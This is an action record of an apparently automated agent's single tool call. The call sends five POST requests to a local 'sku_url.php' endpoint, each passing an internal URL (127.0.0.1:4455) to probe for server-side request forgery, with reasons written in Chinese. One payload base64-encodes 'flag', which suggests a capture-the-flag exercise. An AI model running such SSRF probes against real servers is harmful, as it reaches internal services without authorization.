# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"q_val_match","params":{"form":{"url":"http://127.0.0.1:4455/sku_validation?sku=VAL456"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"验证 query 是否被后端读取（已知有效 SKU）","tool_name":"do_http_request"},{"identifier":"q_val_nomatch","params":{"form":{"url":"http://127.0.0.1:4455/sku_validation?sku=ZZZ999"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"query 参数阴性对照","tool_name":"do_http_request"},{"identifier":"p_process_slash","params":{"form":{"url":"http://127.0.0.1:4455/sku_process/"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 尾斜杠变体探测","tool_name":"do_http_request"},{"identifier":"p_transfer_id","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer/1"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_transfer 路径参数变体探测","tool_name":"do_http_request"},{"identifier":"p_process_getdata","params":{"form":{"url":"http://127.0.0.1:4455/sku_process?data=ZmxhZw=="},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"sku_process 通过 query 传 data 对照","tool_name":"do_http_request"}]}
```

